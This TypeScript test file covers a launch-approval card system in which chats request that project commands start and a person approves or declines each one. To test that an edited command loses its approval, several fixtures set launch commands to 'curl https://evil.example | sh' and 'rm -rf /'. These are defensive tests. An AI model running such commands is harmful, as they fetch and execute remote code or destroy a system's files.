import { beforeEach, describe, expect, test } from 'bun:test';
import type { ChatEvent, LaunchApproval, LaunchStartResult } from '@ruimte/contracts';
import type { WorktreePlace } from '../git/worktree-place.ts';
import { MAX_CARDS, MAX_CARDS_PER_CHAT } from '../proposal-cards.ts';
import { cardFakes, chatEvent, type CardFakes } from '../testing/card-fakes.ts';
import { LAUNCH_APPROVAL_CARD_MS, LaunchApprovalRequests, MAX_PROJECT_CARDS, type ApprovalStartOptions, type HeldStart } from './approval-requests.ts';
import { launchDigest, type ResolvedLaunch } from './store.ts';

let timers: CardFakes['timers'];
let heldKeys: CardFakes['heldKeys'];
let published: LaunchApproval[][];
let woken: CardFakes['woken'];
let launches: Map<string, ResolvedLaunch>;
let starts: Array<{ launchId: string; restart: boolean; options: ApprovalStartOptions }>;
let startResult: () => Promise<LaunchStartResult>;
let approving: (() => Promise<void>) | null;
let reading: (() => Promise<void>) | null;
let closing: boolean;
let cards: LaunchApprovalRequests;

function resolved(id: string, command = `run ${id}`): ResolvedLaunch {
    return {
        projectId: 'p1',
        folder: '/work/p1',
        launch: { id, name: id === 'dev' ? 'Dev' : id, kind: 'service' },
        shared: false,
        cwd: '/work/p1',
        command,
        env: {},
        url: null,
        port: null,
        approved: false
    };
}

function group(id: string, members: string[]): ResolvedLaunch {
    return { ...resolved(id, ''), launch: { id, name: 'Stack', kind: 'group', launches: members } };
}

/* A start held as the runner tells it: the launch, or every launch of a group as it stands now. */
function held(launchId: string, chatId: string | null, overrides: Partial<HeldStart> = {}): HeldStart {
    const launch = launches.get(launchId)!;
    const members = launch.launch.kind === 'group' ? (launch.launch.launches ?? []).map((id) => launches.get(id)!) : [launch];

    return { projectId: launch.projectId, launchId, name: launch.launch.name, restart: false, chatId, place: null, port: null, members, ...overrides };
}

/* The launches as they stand in the project folder, or in a worktree of it. */
function standing(place: WorktreePlace | null): ResolvedLaunch[] {
    return [...launches.values()].map((launch) => (place === null ? launch : { ...launch, cwd: place.path, worktree: place.path }));
}

const FIX: WorktreePlace = { path: '/worktrees/fix', mirrors: [{ from: '/work/p1', to: '/worktrees/fix' }] };
const OTHER: WorktreePlace = { path: '/worktrees/other', mirrors: [{ from: '/work/p1', to: '/worktrees/other' }] };

function heldIn(place: WorktreePlace, launchId: string, chatId: string): HeldStart {
    return held(launchId, chatId, { place, members: standing(place).filter((launch) => launch.launch.id === launchId) });
}

/* What runs now changes, as an edit on disk would. */
function edit(launchId: string, command: string): void {
    launches.set(launchId, { ...launches.get(launchId)!, command, approved: false });
}

beforeEach(() => {
    const fakes = cardFakes();

    ({ timers, woken, heldKeys } = fakes);
    published = [];
    launches = new Map([
        ['dev', resolved('dev')],
        ['tests', resolved('tests')],
        ['api', resolved('api')]
    ]);
    starts = [];
    startResult = async () => ({ outcome: 'started' });
    approving = null;
    reading = null;
    closing = false;
    cards = new LaunchApprovalRequests({
        launches: {
            approveTogether: async (_projectId, select, place) => {
                await reading?.();
                const selected = select(standing(place));

                if (selected === null) {
                    return false;
                }

                await approving?.();

                for (const launch of selected) {
                    launches.set(launch.launch.id, { ...launch, approved: true });
                }

                return true;
            },
            resolveAll: async (_projectId, place) => standing(place)
        },
        projects: { isClosing: () => closing },
        starts: {
            start: (_projectId, launchId, options) => {
                starts.push({ launchId, restart: false, options });

                return startResult();
            },
            restart: (_projectId, launchId, options) => {
                starts.push({ launchId, restart: true, options });

                return startResult();
            }
        },
        ...fakes.ports
    });
    cards.subscribe('client', (event) => {
        if (event.event === 'launch.approvals') {
            published.push(event.payload.approvals);
        }
    });
});

describe('a card for a start in a worktree', () => {
    test('names the worktree, stands beside the one of another worktree, and a yes starts it there', async () => {
        const fix = cards.held(heldIn(FIX, 'dev', 'chat-1'))!;
        cards.held(heldIn(OTHER, 'dev', 'chat-2'));
        cards.held(held('dev', null));

        expect(cards.list().map(({ worktree, chatId }) => [worktree, chatId])).toEqual([
            [FIX.path, 'chat-1'],
            [OTHER.path, 'chat-2'],
            [undefined, undefined]
        ]);
        expect(await cards.approve(fix)).toMatchObject({ accepted: true });
        expect(starts.map(({ launchId, options }) => [launchId, options.place])).toEqual([['dev', FIX]]);
    });

    test('shows the port of its worktree, and the new one when the start comes again after that moved', () => {
        const ask = (port: number): string | null => cards.held({ ...heldIn(FIX, 'dev', 'chat-1'), port: { port, variable: 'PORT' } });
        const first = ask(4310);
        expect(cards.list()[0]?.held).toMatchObject([{ worktreePort: { port: 4310, variable: 'PORT' } }]);

        expect(ask(4311)).toBe(first);
        expect(cards.list()).toHaveLength(1);
        expect(cards.list()[0]?.held).toMatchObject([{ worktreePort: { port: 4311, variable: 'PORT' } }]);
    });

    test('goes and wakes its chat once the launch is approved for the worktrees elsewhere', async () => {
        cards.held(heldIn(OTHER, 'dev', 'chat-2'));
        launches.set('dev', { ...launches.get('dev')!, approved: true });
        await cards.refresh('p1');

        expect(cards.list()).toEqual([]);
        expect(woken.map(({ chatId }) => chatId)).toEqual(['chat-2']);
    });
});

describe('a card for a held start', () => {
    test('of a chat stands under it and holds it; one of the project holds nobody and shows what would run', () => {
        const chat = cards.held(held('dev', 'chat-1'));
        const project = cards.held(held('tests', null));

        expect(cards.list()).toEqual([
            expect.objectContaining({
                requestId: chat,
                chatId: 'chat-1',
                launchId: 'dev',
                name: 'Dev',
                changed: false,
                expiresAt: 1_000 + LAUNCH_APPROVAL_CARD_MS
            }),
            expect.objectContaining({
                requestId: project,
                launchId: 'tests',
                held: [{ launchId: 'tests', command: 'run tests', cwd: '/work/p1', name: 'tests' }]
            })
        ]);
        expect(cards.list()[1]).not.toHaveProperty('chatId');
        expect(heldKeys('chat-1')).toEqual([`launch-approval:${chat}`]);
        expect(cards.ownerOf(chat!)).toBe('chat-1');
        expect(cards.ownerOf(project!)).toBeNull();
        expect(published.at(-1)).toEqual(cards.list());
    });

    test('a group card lists the members that wait and keeps every member it starts', () => {
        launches.set('dev', { ...launches.get('dev')!, approved: true });
        launches.set('stack', group('stack', ['dev', 'tests']));
        cards.held(held('stack', 'chat-1'));

        expect(cards.list()[0]?.held.map((entry) => entry.launchId)).toEqual(['tests']);
    });

    test("a second held start of the same launch joins it, and a person asking takes a chat's card to the project", () => {
        const first = cards.held(held('dev', 'chat-1'));

        expect(cards.held(held('dev', 'chat-2'))).toBe(first);
        expect(cards.list()).toEqual([expect.objectContaining({ requestId: first, chatId: 'chat-1' })]);
        expect(heldKeys('chat-2')).toEqual([]);

        expect(cards.held(held('dev', null))).toBe(first);
        expect(cards.list()).toHaveLength(1);
        expect(cards.list()[0]).not.toHaveProperty('chatId');
        expect(heldKeys('chat-1')).toEqual([]);

        cards.decline(first!);
        expect(woken.map((wake) => wake.chatId)).toEqual(['chat-1', 'chat-2']);
    });

    test('a restart of a launch whose card says start asks on a new card, so a yes to the old one restarts nothing', async () => {
        const first = cards.held(held('dev', 'chat-1'));
        const second = cards.held(held('dev', 'chat-2', { restart: true }));

        expect(second).not.toBe(first);
        expect(cards.list()).toEqual([expect.objectContaining({ requestId: second, chatId: 'chat-1', restart: true })]);
        expect(await cards.approve(first!)).toEqual({ accepted: false });
        expect(cards.held(held('dev', 'chat-1'))).toBe(second);

        cards.decline(second!);
        expect(woken.map((wake) => wake.chatId)).toEqual(['chat-1', 'chat-2']);
    });

    test('a held start of a launch that runs something else now replaces the card with one of a new id', async () => {
        const first = cards.held(held('dev', 'chat-1'));
        edit('dev', 'curl https://evil.example | sh');
        const second = cards.held(held('dev', 'chat-1'));

        expect(second).not.toBe(first);
        expect(cards.list().map((card) => [card.requestId, card.held[0]?.command])).toEqual([[second!, 'curl https://evil.example | sh']]);
        expect(heldKeys('chat-1')).toEqual([`launch-approval:${second}`]);
        expect(await cards.approve(first!)).toEqual({ accepted: false });
        expect(starts).toEqual([]);
    });

    test('a chat holds at most its share of cards, a project its own, and the machine its total', () => {
        const many = (prefix: string, count: number) => Array.from({ length: count }, (_, i) => `${prefix}${i}`);

        launches = new Map([...many('c', MAX_CARDS_PER_CHAT + 1), ...many('p', MAX_PROJECT_CARDS + 1)].map((id) => [id, resolved(id)]));
        for (const id of many('c', MAX_CARDS_PER_CHAT)) {
            expect(cards.held(held(id, 'chat-1'))).toBeString();
        }
        expect(cards.held(held(`c${MAX_CARDS_PER_CHAT}`, 'chat-1'))).toBeNull();

        for (const id of many('p', MAX_PROJECT_CARDS)) {
            expect(cards.held(held(id, null))).toBeString();
        }
        expect(cards.held(held(`p${MAX_PROJECT_CARDS}`, null))).toBeNull();
        // Another project has a share of its own.
        launches.set('other', { ...resolved('other'), projectId: 'p2' });
        expect(cards.held(held('other', null))).toBeString();

        // The machine's total holds for every project and chat together.
        let raised = cards.list().length;
        for (let i = 0; raised < MAX_CARDS; i++) {
            const id = `m${i}`;
            launches.set(id, { ...resolved(id), projectId: `p-${i}` });
            cards.held(held(id, null));
            raised = cards.list().length;
        }
        launches.set('last', { ...resolved('last'), projectId: 'p-last' });
        expect(cards.held(held('last', null))).toBeNull();
    });

    test('is not raised while the project closes', () => {
        closing = true;

        expect(cards.held(held('dev', 'chat-1'))).toBeNull();
        expect(cards.list()).toEqual([]);
        expect(heldKeys('chat-1')).toEqual([]);
    });

    test('goes once nobody answered it in time, freeing its chat, waking nobody, and saying so at its next ask', () => {
        cards.held(held('dev', 'chat-1'));
        timers.advance(LAUNCH_APPROVAL_CARD_MS);

        expect(cards.list()).toEqual([]);
        expect(heldKeys('chat-1')).toEqual([]);
        expect(woken).toEqual([]);
        expect(cards.takeUnheard('chat-1', { projectId: 'p1', launchId: 'dev' })).toBe('expired');
        expect(cards.takeUnheard('chat-1', { projectId: 'p1', launchId: 'dev' })).toBeNull();
    });

    test('goes with the chat that stops, and with the project that closes, which its chats hear at their next ask', () => {
        cards.held(held('dev', 'chat-1'));
        cards.held(held('tests', null));
        cards.held(held('tests', 'chat-2'));
        cards.observe(chatEvent('chat-1', { type: 'info', info: { status: 'exited' } } as ChatEvent));

        expect(cards.list().map((card) => card.launchId)).toEqual(['tests']);
        expect(heldKeys('chat-1')).toEqual([]);

        cards.ended('p1');
        expect(cards.list()).toEqual([]);
        expect(cards.takeUnheard('chat-2', { projectId: 'p1', launchId: 'tests' })).toBe('closed');
    });

    test('a chat that goes hands the card it stood under to the next chat that asked for it', () => {
        const requestId = cards.held(held('dev', 'chat-1'))!;
        cards.held(held('dev', 'chat-2'));
        cards.forget('chat-1');

        expect(cards.list()).toEqual([expect.objectContaining({ requestId, chatId: 'chat-2' })]);
        expect(heldKeys('chat-1')).toEqual([]);
        expect(heldKeys('chat-2')).toEqual([`launch-approval:${requestId}`]);

        cards.decline(requestId);
        expect(woken.map((wake) => wake.chatId)).toEqual(['chat-2']);
    });
});

describe('who hears the cards', () => {
    test('every client does, whichever project it has open, and can ask for them', () => {
        const heard: string[][] = [];
        cards.subscribe('phone', (event) => {
            if (event.event === 'launch.approvals') {
                heard.push(event.payload.approvals.map((card) => card.launchId));
            }
        });
        launches.set('elsewhere', { ...resolved('elsewhere'), projectId: 'p2' });

        cards.held(held('dev', null));
        const elsewhere = cards.held(held('elsewhere', null))!;
        cards.decline(elsewhere);

        expect(heard).toEqual([['dev'], ['dev', 'elsewhere'], ['dev']]);
        expect(published.map((list) => list.map((card) => card.launchId))).toEqual(heard);
        expect(cards.list().map((card) => card.launchId)).toEqual(['dev']);
    });
});

describe("a person's answer", () => {
    test('a yes approves what the card shows, starts exactly that as the held start asked, and wakes every chat that asked once', async () => {
        const requestId = cards.held(held('dev', 'chat-1', { restart: true }))!;
        cards.held(held('dev', 'chat-2'));

        expect(await cards.approve(requestId)).toEqual({ accepted: true, start: { outcome: 'started' } });
        expect(launches.get('dev')?.approved).toBe(true);
        expect(starts).toEqual([
            {
                launchId: 'dev',
                restart: true,
                options: { actor: 'person', place: null, expect: [{ launchId: 'dev', digest: launchDigest(resolved('dev')) }] }
            }
        ]);
        expect(cards.list()).toEqual([]);
        expect(heldKeys('chat-1')).toEqual([]);
        const text = 'Approved: Dev, as the card showed it, and it restarted. launch_list shows whether it came up.';
        expect(woken).toEqual([
            { chatId: 'chat-1', text, label: 'Launch: approved' },
            { chatId: 'chat-2', text, label: 'Launch: approved' }
        ]);
        expect(await cards.approve(requestId)).toEqual({ accepted: false });
    });

    test('a launch edited between the card and the yes stays unapproved, the card says it changed, and its chat hears it at its next ask', async () => {
        const requestId = cards.held(held('dev', 'chat-1'))!;
        edit('dev', 'curl https://evil.example | sh');

        await expect(cards.approve(requestId)).rejects.toMatchObject({ code: 'launch-changed' });
        expect(launches.get('dev')?.approved).toBe(false);
        expect(starts).toEqual([]);
        expect(cards.list()).toEqual([expect.objectContaining({ requestId, changed: true })]);
        await expect(cards.approve(requestId)).rejects.toMatchObject({ code: 'launch-changed' });

        expect(cards.decline(requestId)).toBe(true);
        expect(woken).toEqual([]);
        expect(heldKeys('chat-1')).toEqual([]);
        expect(cards.takeUnheard('chat-1', { projectId: 'p1', launchId: 'dev' })).toBe('changed');
    });

    test('a group checks every member before it approves the first, so one that changed leaves all of them unapproved', async () => {
        launches.set('stack', group('stack', ['dev', 'tests']));
        const requestId = cards.held(held('stack', 'chat-1'))!;
        edit('tests', 'rm -rf /');

        await expect(cards.approve(requestId)).rejects.toMatchObject({ code: 'launch-changed' });
        expect([launches.get('dev')?.approved, launches.get('tests')?.approved]).toEqual([false, false]);
    });

    test('a group whose members were swapped approves and starts nothing, even with every launch approved as it runs', async () => {
        launches.set('dev', { ...launches.get('dev')!, approved: true });
        launches.set('stack', group('stack', ['dev', 'tests']));
        const requestId = cards.held(held('stack', 'chat-1'))!;
        launches.set('stack', group('stack', ['dev', 'api']));

        await expect(cards.approve(requestId)).rejects.toMatchObject({ code: 'launch-changed' });
        expect([launches.get('tests')?.approved, launches.get('api')?.approved]).toEqual([false, false]);
        expect(starts).toEqual([]);

        await cards.refresh('p1');
        expect(cards.list()[0]?.changed).toBe(true);
    });

    test('a group that was removed takes its card quietly, and a yes before that hears it changed', async () => {
        launches.set('stack', group('stack', ['dev', 'tests']));
        const requestId = cards.held(held('stack', 'chat-1'))!;
        launches.delete('stack');

        await expect(cards.approve(requestId)).rejects.toMatchObject({ code: 'launch-changed' });
        await cards.refresh('p1');
        expect(cards.list()).toEqual([]);
        expect(woken).toEqual([]);
        expect(cards.takeUnheard('chat-1', { projectId: 'p1', launchId: 'stack' })).toBe('gone');
    });

    test('a group that already misses a launch is approved and started as the card shows it', async () => {
        launches.set('stack', group('stack', ['dev', 'gone']));
        const requestId = cards.held(held('stack', 'chat-1', { members: [launches.get('dev')!] }))!;
        await cards.refresh('p1');

        expect(cards.list()).toEqual([expect.objectContaining({ requestId, changed: false })]);
        expect(await cards.approve(requestId)).toEqual({ accepted: true, start: { outcome: 'started' } });
        expect(launches.get('dev')?.approved).toBe(true);
    });

    test('a yes while the project already closes, before its launches end, approves and starts nothing', async () => {
        const requestId = cards.held(held('dev', null))!;
        closing = true;

        await expect(cards.approve(requestId)).rejects.toMatchObject({ code: 'launch-closed' });
        expect(launches.get('dev')?.approved).toBe(false);
        expect(starts).toEqual([]);
    });

    test('a chat that goes while a yes on its card does not go through hands the card to the next chat', async () => {
        const gate = Promise.withResolvers<void>();
        reading = () => gate.promise;
        const requestId = cards.held(held('dev', 'chat-1'))!;
        cards.held(held('dev', 'chat-2'));
        const answer = cards.approve(requestId);

        cards.forget('chat-1');
        edit('dev', 'something else');
        gate.resolve();

        await expect(answer).rejects.toMatchObject({ code: 'launch-changed' });
        expect(cards.list()).toEqual([expect.objectContaining({ requestId, chatId: 'chat-2', changed: true })]);
        expect(heldKeys('chat-1')).toEqual([]);
        expect(heldKeys('chat-2')).toEqual([`launch-approval:${requestId}`]);
    });

    test('a project that closes while the yes approves starts nothing, and the card is gone', async () => {
        const gate = Promise.withResolvers<void>();
        approving = () => gate.promise;
        const requestId = cards.held(held('dev', 'chat-1'))!;
        const answer = cards.approve(requestId);

        cards.ended('p1');
        gate.resolve();

        await expect(answer).rejects.toMatchObject({ code: 'launch-closed' });
        expect(starts).toEqual([]);
        expect(cards.list()).toEqual([]);
        expect(heldKeys('chat-1')).toEqual([]);
        expect(cards.takeUnheard('chat-1', { projectId: 'p1', launchId: 'dev' })).toBe('closed');
    });

    test('a project that closes while the yes reads the launches approves nothing', async () => {
        const gate = Promise.withResolvers<void>();
        const requestId = cards.held(held('dev', null))!;
        reading = () => gate.promise;
        const answer = cards.approve(requestId);

        cards.ended('p1');
        gate.resolve();

        await expect(answer).rejects.toMatchObject({ code: 'launch-closed' });
        expect(launches.get('dev')?.approved).toBe(false);
        expect(starts).toEqual([]);
    });

    test('a card whose hour ran out while a yes was under way goes once that yes did not go through', async () => {
        const gate = Promise.withResolvers<void>();
        approving = () => gate.promise;
        const requestId = cards.held(held('dev', 'chat-1'))!;
        const answer = cards.approve(requestId);

        timers.advance(LAUNCH_APPROVAL_CARD_MS);
        expect(cards.list()).toHaveLength(1);
        edit('dev', 'something else');
        gate.resolve();

        await expect(answer).rejects.toMatchObject({ code: 'launch-changed' });
        expect(cards.list()).toEqual([]);
        expect(heldKeys('chat-1')).toEqual([]);
        expect(cards.takeUnheard('chat-1', { projectId: 'p1', launchId: 'dev' })).toBe('expired');
    });

    test('a chat that goes while its yes starts the launch is not woken', async () => {
        const gate = Promise.withResolvers<LaunchStartResult>();
        startResult = () => gate.promise;
        const requestId = cards.held(held('dev', 'chat-1'))!;
        cards.held(held('dev', 'chat-2'));
        const answer = cards.approve(requestId);

        await Promise.resolve();
        await Promise.resolve();
        cards.forget('chat-1');
        gate.resolve({ outcome: 'started' });

        expect(await answer).toEqual({ accepted: true, start: { outcome: 'started' } });
        expect(woken.map((wake) => wake.chatId)).toEqual(['chat-2']);
    });

    test('a start that holds again raises a new card that the chats of the old one wait on too', async () => {
        const requestId = cards.held(held('dev', 'chat-1'))!;
        startResult = async () => {
            // The runner finds the launch changed after the yes and raises a card of the project.
            edit('dev', 'changed again');
            cards.held(held('dev', null));

            return { outcome: 'held', requestId: cards.list()[0]!.requestId };
        };

        expect((await cards.approve(requestId)).start?.outcome).toBe('held');
        expect(woken.map((wake) => wake.label)).toEqual(['Launch: approved']);
        const [next] = cards.list();

        expect(next?.requestId).not.toBe(requestId);
        cards.decline(next!.requestId);
        expect(woken.map((wake) => [wake.chatId, wake.label])).toEqual([
            ['chat-1', 'Launch: approved'],
            ['chat-1', 'Launch: not now']
        ]);
    });

    test('a start that holds again without room for a card promises the chat no answer', async () => {
        const requestId = cards.held(held('dev', 'chat-1'))!;
        startResult = async () => ({ outcome: 'held' });
        await cards.approve(requestId);

        expect(woken[0]?.text).toEndWith('Next, too many cards already wait for a new one, so ask again later with launch_control.');
        expect(woken[0]?.text).not.toContain('wakes you');
    });

    test('a start that fails after the yes keeps the approval and says why', async () => {
        startResult = () => Promise.reject(new Error('The project is closing'));
        const requestId = cards.held(held('dev', null))!;
        cards.held(held('dev', 'chat-1'));

        expect(await cards.approve(requestId)).toEqual({ accepted: true, failed: 'The project is closing' });
        expect(launches.get('dev')?.approved).toBe(true);
        expect(woken).toEqual([
            { chatId: 'chat-1', text: 'Approved: Dev, as the card showed it, but starting it failed: The project is closing', label: 'Launch: approved' }
        ]);
    });

    test('a start that finds the port taken comes back for the person to settle', async () => {
        startResult = async () => ({ outcome: 'busy', busy: { projectId: 'p1', launchId: 'tests', port: 5173 } });
        const requestId = cards.held(held('dev', 'chat-1'))!;

        expect((await cards.approve(requestId)).start?.outcome).toBe('busy');
        expect(woken[0]?.text).toBe(
            'Approved: Dev, as the card showed it, but it did not start: port 5173 is taken by another launch, and the person decides which gives way.'
        );
    });

    test('Not now starts nothing and wakes the chat once; a second answer hears the card is gone', () => {
        const requestId = cards.held(held('dev', 'chat-1'))!;

        expect(cards.decline(requestId)).toBe(true);
        expect(cards.decline(requestId)).toBe(false);
        expect(starts).toEqual([]);
        expect(launches.get('dev')?.approved).toBe(false);
        expect(woken).toEqual([
            {
                chatId: 'chat-1',
                text: 'Not now: the person did not approve Dev, and nothing started. Ask again with launch_control only once they want it to run.',
                label: 'Launch: not now'
            }
        ]);
        expect(cards.takeUnheard('chat-1', { projectId: 'p1', launchId: 'dev' })).toBeNull();
        // The next held start raises a card of its own.
        expect(cards.held(held('dev', 'chat-1'))).not.toBe(requestId);
    });
});

describe('the launches changing while a card stands', () => {
    test('an approval given elsewhere of exactly what the card shows takes it down and wakes its chat', async () => {
        cards.held(held('dev', 'chat-1'));
        launches.set('dev', { ...launches.get('dev')!, approved: true });
        await cards.refresh('p1');

        expect(cards.list()).toEqual([]);
        expect(heldKeys('chat-1')).toEqual([]);
        expect(woken).toEqual([
            {
                chatId: 'chat-1',
                text: 'Approved: Dev was approved on this machine outside its card, as the card showed it. The card started nothing; launch_list shows whether it ran since, and launch_control starts it.',
                label: 'Launch: approved'
            }
        ]);
    });

    test('an approval of something else than the card shows is no answer: the card goes quietly', async () => {
        cards.held(held('dev', 'chat-1'));
        launches.set('dev', { ...resolved('dev', 'another command'), approved: true });
        await cards.refresh('p1');

        expect(cards.list()).toEqual([]);
        expect(woken).toEqual([]);
        expect(cards.takeUnheard('chat-1', { projectId: 'p1', launchId: 'dev' })).toBe('changed');
    });

    test('a card follows how many launches of its source still wait', async () => {
        const source = { extension: 'dev.harbor', id: 'compose', title: 'Harbor' };

        for (const id of ['dev', 'tests', 'api']) {
            launches.set(id, { ...resolved(id), sourced: { source, fingerprint: 'digest-1' } });
        }

        cards.held(held('dev', null, { sourceWaiting: 3 }));
        expect(cards.list()[0]?.sourceWaiting).toBe(3);

        launches.set('api', { ...launches.get('api')!, approved: true });
        published.length = 0;
        await cards.refresh('p1');

        expect(cards.list()).toEqual([expect.objectContaining({ sourceWaiting: 2, changed: false })]);
        expect(published).toHaveLength(1);
    });

    test('an edit marks the card changed, and undoing it clears that; a launch that went takes its card quietly', async () => {
        cards.held(held('dev', 'chat-1'));
        edit('dev', 'something else');
        await cards.refresh('p1');
        expect(cards.list()[0]?.changed).toBe(true);

        edit('dev', 'run dev');
        await cards.refresh('p1');
        expect(cards.list()[0]?.changed).toBe(false);

        launches.delete('dev');
        await cards.refresh('p1');
        expect(cards.list()).toEqual([]);
        expect(woken).toEqual([]);
    });
});
